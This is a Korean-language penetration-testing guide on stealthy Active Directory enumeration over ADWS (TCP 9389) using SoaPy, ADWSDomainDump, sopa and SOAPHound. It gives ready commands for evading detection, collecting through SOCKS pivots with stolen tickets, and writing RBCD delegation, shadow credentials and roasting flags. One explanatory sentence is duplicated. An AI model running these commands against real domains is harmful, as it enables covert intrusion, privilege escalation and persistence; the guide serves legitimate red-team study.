# <span class="translation-source-anchor" id="active-directory-web-services-adws-enumeration--stealth-collection"></span>Active Directory Web Services(ADWS) 열거 및 은밀한 수집

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="what-is-adws"></span>ADWS란?

Active Directory Web Services(ADWS)는 **Windows Server 2008 R2 이후 모든 도메인 컨트롤러에서 기본적으로 활성화**되어 있으며 TCP **9389** 포트에서 수신 대기합니다.  이름과는 달리 **HTTP는 전혀 사용되지 않습니다**.  대신 이 서비스는 독점적인 .NET 프레이밍 프로토콜 스택을 통해 LDAP 스타일의 데이터를 노출합니다.<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>

* MC-NBFX → MC-NBFSE → MS-NNS → MC-NMF

트래픽이 이러한 바이너리 SOAP 프레임 안에 캡슐화되어 흔히 사용되지 않는 포트를 통해 전송되므로, **ADWS를 통한 열거는 기존 LDAP/389 및 636 트래픽보다 검사, 필터링 또는 시그니처 탐지를 당할 가능성이 훨씬 낮습니다**.  공격자 입장에서는 다음과 같은 이점이 있습니다.<sup>[[1]](#references)[[7]](#references)</sup>

* 더 은밀한 정찰 – 블루팀은 LDAP 쿼리에 집중하는 경우가 많습니다.
* SOCKS 프록시를 통해 9389/TCP를 터널링하여 **Windows가 아닌 호스트(Linux, macOS)** 에서도 수집할 수 있습니다.
* LDAP를 통해 얻을 수 있는 것과 동일한 데이터(사용자, 그룹, ACL, 스키마 등)는 물론, **RBCD**용 `msDs-AllowedToActOnBehalfOfOtherIdentity`와 같은 **쓰기** 작업도 수행할 수 있습니다.

ADWS 상호작용은 WS-Enumeration을 통해 구현됩니다. 모든 쿼리는 LDAP 필터/특성을 정의하고 `Enumerate` 메시지로 시작하여 `EnumerationContext` GUID를 반환합니다. 이후 하나 이상의 `Pull` 메시지를 통해 서버가 정의한 결과 창 크기만큼 데이터를 스트리밍합니다.<sup>[[7]](#references)</sup> 컨텍스트는 약 30분 후 만료되므로, 상태가 손실되지 않도록 도구는 결과를 페이지 단위로 가져오거나 필터를 분할해야 합니다(CN별 접두사 쿼리). 따라서 상태를 잃지 않으려면 도구에서 결과를 페이지 단위로 가져오거나 필터를 분할해야 합니다(CN별 접두사 쿼리).<sup>[[8]](#references)</sup> 보안 설명자를 요청할 때는 SACL을 제외하기 위해 `LDAP_SERVER_SD_FLAGS_OID` 컨트롤을 지정하세요. 그렇지 않으면 ADWS는 SOAP 응답에서 `nTSecurityDescriptor` 특성을 그대로 삭제합니다.

> 참고: ADWS는 여러 RSAT GUI/PowerShell 도구에서도 사용되므로, 트래픽이 정상적인 관리자 활동과 섞여 보일 수 있습니다.

## <span class="translation-source-anchor" id="soapy--native-python-client"></span>SoaPy – 기본 Python 클라이언트

[SoaPy](https://github.com/logangoins/soapy)는 **ADWS 프로토콜 스택을 순수 Python으로 완전히 재구현한 도구**입니다.  NBFX/NBFSE/NNS/NMF 프레임을 바이트 단위로 그대로 생성하므로, .NET 런타임을 사용하지 않고도 유닉스 계열 시스템에서 데이터를 수집할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-features"></span>주요 기능

* **SOCKS를 통한 프록시 연결**을 지원합니다(C2 임플란트에서 유용).
* LDAP의 `-q '(objectClass=user)'`와 동일한 세밀한 검색 필터를 사용할 수 있습니다.
* RBCD, SPN, 계정 플래그 및 키 자격 증명을 대상으로 하는 **쓰기** 작업을 지원합니다.<sup>[[2]](#references)</sup>
* SOAPy 출력은 **BOFHound**로 구문 분석한 뒤 BloodHound로 가져올 수 있습니다.<sup>[[2]](#references)[[3]](#references)</sup>
* 사람이 읽기 쉬운 형식이 필요할 때 타임스탬프와 `userAccountControl`을 보기 좋게 변환하는 `--parse` 플래그를 제공합니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="targeted-collection-flags--write-operations"></span>대상 지정 수집 플래그 및 쓰기 작업

SoaPy에는 ADWS를 통해 가장 흔히 수행되는 LDAP 헌팅 작업을 재현하는 엄선된 옵션이 포함되어 있습니다. `--users`, `--computers`, `--groups`, `--spns`, `--asreproastable`, `--admins`, `--constrained`, `--unconstrained`, `--rbcds`, 또한 사용자 지정 가져오기를 위한 원시 `--query` / `--filter` 옵션도 제공합니다. `--rbcd <source>` ( `msDs-AllowedToActOnBehalfOfOtherIdentity` 설정), `--spn <service/cn>` (표적 Kerberoasting을 위한 SPN 준비), `--asrep` ( `userAccountControl`에서 `DONT_REQ_PREAUTH` 전환)와 같은 쓰기 프리미티브를 함께 사용하세요.<sup>[[2]](#references)</sup>

`samAccountName`과 `servicePrincipalName`만 반환하는 표적 SPN 검색 예시:

```bash
SOAPy corp.local/alice:'Winter2025!'@dc01.corp.local \
      --spns -f samAccountName,servicePrincipalName --parse
```

같은 호스트/자격 증명을 사용해 발견 사항을 즉시 무기화하세요. 이미 RBCD가 구성된 객체를 `--rbcds`로 덤프하고, 그런 다음 `--rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'`를 적용해 리소스 기반 제한 위임 체인을 준비하세요(전체 악용 방법은 [리소스 기반 제한 위임](resource-based-constrained-delegation.md) 참조).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="installation-operator-host"></span>설치(운영자 호스트)

업스트림 저장소에서 최신 SOAPy CLI를 설치하세요. 실행 파일 이름은 Unix 계열 시스템에서 대소문자를 구분합니다.<sup>[[2]](#references)[[9]](#references)</sup>

```bash
pipx install git+https://github.com/logangoins/SOAPy
```

### <span class="translation-source-anchor" id="ticket-only-collection-through-a-socks-pivot"></span>SOCKS 피벗을 통한 티켓만 사용한 수집

초기 거점에서 평문 암호 없이 Kerberos 티켓만 얻은 경우, [티켓 전달](pass-the-ticket.md)에 설명된 대로 `.kirbi` 티켓을 `ccache`로 변환한 다음 해당 캐시를 사용하도록 SOAPy를 지정하세요. DC의 LDAP 서비스용 티켓은 문서화된 SOAPy ADWS 워크플로에서 사용할 수 있습니다. ADWS와 Kerberos 트래픽을 모두 피벗을 통해 라우팅하세요.<sup>[[9]](#references)</sup>

```bash
KRB5CCNAME=ticket.ccache proxychains4 SOAPy -k \
  corp.local/alice@dc01.corp.local -q '(objectClass=computer)'
```

### <span class="translation-source-anchor" id="shadow-credentials-over-adws"></span>ADWS를 통한 섀도 자격 증명

현재 주체가 대상 객체의 `msDS-KeyCredentialLink`에 쓸 수 있다면 SOAPy를 사용해 ADWS를 통해 키 자격 증명을 추가하고 해당 PFX를 내보낼 수 있습니다. 전체 특성을 지우는 대신 정확하게 제거할 수 있도록 반환된 DeviceID를 기록해 두세요. [섀도 자격 증명](acl-persistence-abuse/shadow-credentials.md)에 설명된 대로 PKINIT에 PFX를 사용하세요.<sup>[[10]](#references)</sup>

```bash
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds add --shadow-target targetuser
# After use, remove only the DeviceID returned by the add action:
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds remove --shadow-target targetuser --device-id '<DEVICE_ID>'
```

## <span class="translation-source-anchor" id="adwsdomaindump--ldapdomaindump-over-adws-linuxwindows"></span>ADWSDomainDump – ADWS를 통한 LDAPDomainDump(Linux/Windows)

* `ldapdomaindump`의 포크 버전으로, LDAP 서명 탐지를 줄이기 위해 LDAP 쿼리를 TCP/9389의 ADWS 호출로 대체합니다.
* `--force`를 지정하지 않으면 먼저 9389 포트에 연결할 수 있는지 확인합니다(포트 스캔이 시끄럽거나 필터링될 때는 탐침을 건너뜁니다).
* README에 성공적인 우회 사례가 있는 Microsoft Defender for Endpoint 및 CrowdStrike Falcon 환경에서 테스트되었습니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>설치

```bash
pipx install .
```

### <span class="translation-source-anchor" id="usage"></span>사용법

```bash
adwsdomaindump -u 'thewoods.local\mathijs.verschuuren' -p 'password' -n 10.10.10.1 dc01.thewoods.local
```

일반적인 출력에는 9389 연결 확인, ADWS 바인드, 덤프 시작/완료 로그가 표시됩니다:

```text
[*] Connecting to ADWS host...
[+] ADWS port 9389 is reachable
[*] Binding to ADWS host
[+] Bind OK
[*] Starting domain dump
[+] Domain dump finished
```

## <span class="translation-source-anchor" id="sopa---a-practical-client-for-adws-in-golang"></span>Sopa - Golang으로 구현한 실용적인 ADWS 클라이언트

SOAPy와 마찬가지로 [sopa](https://github.com/Macmod/sopa)는 Golang으로 ADWS 프로토콜 스택(MS-NNS + MC-NMF + SOAP)을 구현하며, 다음과 같은 ADWS 호출을 실행하는 명령줄 플래그를 제공합니다:<sup>[[5]](#references)</sup>

* **객체 검색 및 조회** - `query` / `get`
* **객체 수명 주기** - `create [user|computer|group|ou|container|custom]` 및 `delete`
* **속성 편집** - `attr [add|replace|delete]`
* **계정 관리** - `set-password` / `change-password`
* 그 밖에 `groups`, `members`, `optfeature`, `info [version|domain|forest|dcs]` 등이 있습니다.

### <span class="translation-source-anchor" id="protocol-mapping-highlights"></span>프로토콜 매핑 주요 내용

* LDAP 스타일 검색은 속성 투영, 범위 제어(Base/OneLevel/Subtree) 및 페이지 처리를 포함해 **WS-Enumeration** (`Enumerate` + `Pull`)을 통해 수행됩니다.
* 단일 객체 가져오기는 **WS-Transfer** `Get`을 사용하고, 속성 변경에는 `Put`, 삭제에는 `Delete`를 사용합니다.
* 기본 제공 객체 생성에는 **WS-Transfer ResourceFactory**를 사용하고, 사용자 지정 객체에는 YAML 템플릿을 기반으로 한 **IMDA AddRequest**를 사용합니다.
* 암호 작업은 **MS-ADCAP** 작업(`SetPassword`, `ChangePassword`)입니다.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="unauthenticated-metadata-discovery-mex"></span>인증되지 않은 메타데이터 검색(mex)

ADWS는 자격 증명 없이 WS-MetadataExchange를 노출하므로, 인증 전에 노출 여부를 빠르게 확인할 수 있습니다:<sup>[[5]](#references)</sup>

```bash
sopa mex --dc <DC>
```

### <span class="translation-source-anchor" id="dnsdc-discovery--kerberos-targeting-notes"></span>DNS/DC 검색 및 Kerberos 대상 지정 참고 사항

`--dc`를 생략하고 `--domain`을 지정하면 Sopa는 SRV를 통해 DC를 확인할 수 있습니다. 다음 순서로 쿼리하고 우선순위가 가장 높은 대상을 사용합니다:<sup>[[5]](#references)</sup>

```text
_ldap._tcp.<domain>
_kerberos._tcp.<domain>
```

운영 환경에서는 네트워크 분할 환경에서의 실패를 방지하기 위해 DC가 제어하는 리졸버를 사용하는 것이 좋습니다:

* `--dns <DC-IP>`를 사용하면 **모든** SRV/PTR/정방향 조회가 DC DNS를 거칩니다.
* UDP가 차단되어 있거나 SRV 응답이 큰 경우 `--dns-tcp`를 사용합니다.
* `--dc`가 IP인 경우 sopa는 항상 **역방향 PTR** 조회를 수행합니다. ADWS의 `wsa:To` 주소 필터에는 Kerberos를 사용하지 않더라도 FQDN이 필요합니다. 역방향 영역이 없는 경우 DC FQDN을 직접 지정하세요.<sup>[[5]](#references)</sup>

예시(IP + Kerberos, DC를 통한 DNS 강제 사용):

```bash
sopa info version --dc 192.168.1.10 --dns 192.168.1.10 -k --domain corp.local -u user -p pass
```

### <span class="translation-source-anchor" id="auth-material-options"></span>인증 자료 옵션

일반 텍스트 암호 외에도 sopa는 ADWS 인증에 **NT 해시**, **Kerberos AES 키**, **ccache** 및 **PKINIT 인증서** (PFX 또는 PEM)를 지원합니다. `--aes-key`, `-c`(ccache) 또는 인증서 기반 옵션을 사용하면 Kerberos가 자동으로 적용됩니다.<sup>[[5]](#references)</sup>

```bash
# NT hash
sopa --dc <DC> -d <DOMAIN> -u <USER> -H <NT_HASH> query --filter '(objectClass=user)'

# Kerberos ccache
sopa --dc <DC> -d <DOMAIN> -u <USER> -c <CCACHE> info domain
```

### <span class="translation-source-anchor" id="custom-object-creation-via-templates"></span>템플릿을 통한 사용자 지정 객체 생성

임의의 객체 클래스를 위해 `create custom` 명령은 IMDA `AddRequest`에 대응하는 YAML 템플릿을 사용합니다:<sup>[[5]](#references)</sup>

* `parentDN`과 `rdn`은 컨테이너와 상대 DN을 정의합니다.
* `attributes[].name`에는 `cn` 또는 네임스페이스가 지정된 `addata:cn`을 사용할 수 있습니다.
* `attributes[].type`는 `string|int|bool|base64|hex` 또는 명시적인 `xsd:*`를 허용합니다.
* `ad:relativeDistinguishedName` 또는 `ad:container-hierarchy-parent`는 포함하지 **마세요** . sopa가 이를 주입합니다.
* `hex` 값은 `xsd:base64Binary`로 변환됩니다. 빈 문자열을 설정하려면 `value: ""`를 사용하세요.

## <span class="translation-source-anchor" id="soaphound--high-volume-adws-collection-windows"></span>SOAPHound – 대량 ADWS 수집(Windows)

[FalconForce SOAPHound](https://github.com/FalconForceTeam/SOAPHound)는 모든 LDAP 상호작용을 ADWS 내부에서 처리하고 BloodHound v4 호환 JSON을 출력하는 .NET 수집기입니다. 먼저 `objectSid`, `objectGUID`, `distinguishedName` 및 `objectClass`의 전체 캐시를 한 번 생성한 다음(`--buildcache`), 이를 재사용해 대량 `--bhdump`, `--certdump`(ADCS) 또는 `--dnsdump`(AD 통합 DNS) 작업을 수행하므로 DC 외부로 전송되는 중요 속성은 약 35개뿐입니다. AutoSplit(`--autosplit --threshold <N>`)은 대규모 포리스트에서 30분 EnumerationContext 시간 제한을 넘지 않도록 CN 접두사별로 쿼리를 자동 분할합니다.<sup>[[8]](#references)</sup>

도메인에 가입된 작업자 VM에서의 일반적인 워크플로:

```powershell
# Build cache (JSON map of every object SID/GUID)
SOAPHound.exe --buildcache -c C:\temp\corp-cache.json

# BloodHound collection in autosplit mode, skipping LAPS noise
SOAPHound.exe -c C:\temp\corp-cache.json --bhdump --autosplit --threshold 1200 --nolaps -o C:\temp\BH-output

# ADCS & DNS enrichment for ESC chains
SOAPHound.exe -c C:\temp\corp-cache.json --certdump -o C:\temp\BH-output
SOAPHound.exe --dnsdump -o C:\temp\dns-snapshot
```

내보낸 JSON은 SharpHound/BloodHound 워크플로에 바로 사용할 수 있습니다. 후속 그래프 작성 방법은 [BloodHound 방법론](bloodhound.md)을 참조하세요. AutoSplit을 사용하면 SOAPHound는 수백만 개의 개체가 있는 포리스트에서도 안정적으로 작동하며, ADExplorer 방식의 스냅샷보다 쿼리 수를 줄일 수 있습니다.

## <span class="translation-source-anchor" id="stealth-ad-collection-workflow"></span>은밀한 AD 수집 워크플로

다음 워크플로는 Linux에서 ADWS를 통해 **도메인 및 ADCS 개체**를 열거하고, BloodHound JSON으로 변환한 뒤, 인증서 기반 공격 경로를 탐색하는 방법을 보여 줍니다.

1. 대상 네트워크에서 사용자 시스템까지 **9389/TCP 터널**을 연결합니다(예: Chisel, Meterpreter, SSH 동적 포트 포워딩 등을 사용). `proxychains4.conf`에서 SOCKS5 주소를 설정한 뒤, `proxychains4 SOAPy ...`를 사용해 원시 TCP 클라이언트를 SOCKS로 라우팅합니다. `HTTPS_PROXY`는 이 비 HTTP 프로토콜을 프록시하지 않습니다.<sup>[[9]](#references)</sup>

2. **루트 도메인 개체 수집:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -q '(objectClass=domain)' \
      | tee data/domain.log
```

3. **Configuration NC에서 ADCS 관련 개체 수집:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -dn 'CN=Configuration,DC=ludus,DC=domain' \
      -q '(|(objectClass=pkiCertificateTemplate)(objectClass=CertificationAuthority)(objectClass=pkiEnrollmentService)(objectClass=msPKI-Enterprise-Oid))' \
      | tee data/adcs.log
```

4. **BloodHound 형식으로 변환:**

```bash
bofhound -i data --zip   # produces BloodHound.zip
```

5. BloodHound GUI에서 **ZIP 파일을 업로드**하고 `MATCH (u:User)-[:Can_Enroll*1..]->(c:CertTemplate) RETURN u,c` 같은 Cypher 쿼리를 실행해 인증서 권한 상승 경로(ESC1, ESC8 등)를 확인합니다.

### <span class="translation-source-anchor" id="writing-msds-allowedtoactonbehalfofotheridentity-rbcd"></span>`msDs-AllowedToActOnBehalfOfOtherIdentity` 쓰기(RBCD)

대상 컴퓨터 개체에 대한 쓰기 권한이 있다면, 원시 보안 설명자 문자열 대신 SOAPy의 RBCD 작업을 사용하세요. 여기서 `WEBSRV01$`은 제어 중인 소스이고 `FILE01$`은 속성이 변경되는 대상입니다.<sup>[[2]](#references)</sup>

```bash
SOAPy ludus.domain/jdoe:'P@ssw0rd'@dc.ludus.domain \
      --rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'
```

Kerberos S4U 체인은 [리소스 기반 제한 위임](resource-based-constrained-delegation.md)에서 이어서 진행하세요.

## <span class="translation-source-anchor" id="tooling-summary"></span>도구 요약

| 용도 | 도구 | 참고 |
|---------|------|-------|
| ADWS 열거 | [SoaPy](https://github.com/logangoins/soapy) | Python, SOCKS, 읽기/쓰기 |
| 대량 ADWS 덤프 | [SOAPHound](https://github.com/FalconForceTeam/SOAPHound) | .NET, 캐시 우선, BH/ADCS/DNS 모드 |
| BloodHound 수집 | [BOFHound](https://github.com/bohops/BOFHound) | SoaPy/ldapsearch 로그 변환 |
| 인증서 침해 | [Certipy](https://github.com/ly4k/Certipy) | 동일한 SOCKS를 통해 프록시할 수 있음 |
| ADWS 열거 및 객체 변경 | [sopa](https://github.com/Macmod/sopa) | 알려진 ADWS 엔드포인트와 연동하는 범용 클라이언트로, 열거, 객체 생성, 특성 수정 및 암호 변경을 지원합니다. |



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [SpecterOps – SOAP(y)를 꼭 사용하세요 – ADWS를 이용한 은밀한 AD 수집을 위한 운영자 가이드](https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/)
- [2] [SoaPy GitHub](https://github.com/logangoins/soapy)
- [3] [BOFHound GitHub](https://github.com/bohops/BOFHound)
- [4] [ADWSDomainDump GitHub](https://github.com/mverschu/adwsdomaindump)
- [5] [Sopa GitHub](https://github.com/Macmod/sopa)
- [6] [Microsoft – MC-NBFX, MC-NBFSE, MS-NNS, MC-NMF 사양](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nbfx/)
- [7] [IBM X-Force Red – ADWS를 통한 Active Directory 환경의 은밀한 열거](https://logan-goins.com/2025-02-21-stealthy-enum-adws/)
- [8] [FalconForce – ADWS를 통해 Active Directory 데이터를 수집하는 SOAPHound 도구](https://falconforce.nl/soaphound-tool-to-collect-active-directory-data-via-adws/)
- [9] [SOAPy Wiki – 정찰](https://github.com/logangoins/SOAPy/wiki/Recon)
- [10] [SOAPy 위키 – 사후 익스플로잇](https://github.com/logangoins/SOAPy/wiki/Post%E2%80%90Exploitation)
{{#include ../../banners/hacktricks-training.md}}
